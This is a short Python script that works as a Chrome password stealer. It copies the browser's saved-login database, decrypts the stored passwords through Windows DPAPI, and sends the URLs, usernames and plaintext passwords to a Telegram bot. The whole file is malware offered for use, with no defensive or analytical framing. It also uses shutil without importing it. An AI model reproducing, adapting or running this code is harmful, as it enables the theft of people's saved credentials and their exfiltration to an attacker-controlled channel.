import os
import sqlite3
import json
import requests
from win32crypt import CryptUnprotectData

def steal_chrome_passwords():
    data = []
    chrome_path = os.path.join(os.getenv('LOCALAPPDATA'), 'Google', 'Chrome', 'User Data', 'Default', 'Login Data')
    
    if not os.path.exists(chrome_path):
        return None
    
    temp_db = os.path.join(os.getenv('TEMP'), 'chrome_temp.db')
    shutil.copy2(chrome_path, temp_db)  # Копируем базу
    
    conn = sqlite3.connect(temp_db)
    cursor = conn.cursor()
    cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
    
    for row in cursor.fetchall():
        url, username, encrypted_password = row
        if encrypted_password:
            decrypted = CryptUnprotectData(encrypted_password)[1].decode('utf-8')
            data.append(f"URL: {url}\nLogin: {username}\nPassword: {decrypted}\n")
    
    conn.close()
    os.remove(temp_db)
    return data

def send_to_telegram(data):
    bot_token = "BOT_TOKEN"
    chat_id = "CHAT_ID"
    message = "\n".join(data)
    requests.post(f"https://api.telegram.org/bot{bot_token}/sendMessage?chat_id={chat_id}&text={message}")

if __name__ == "__main__":
    passwords = steal_chrome_passwords()
    if passwords:
        send_to_telegram(passwords)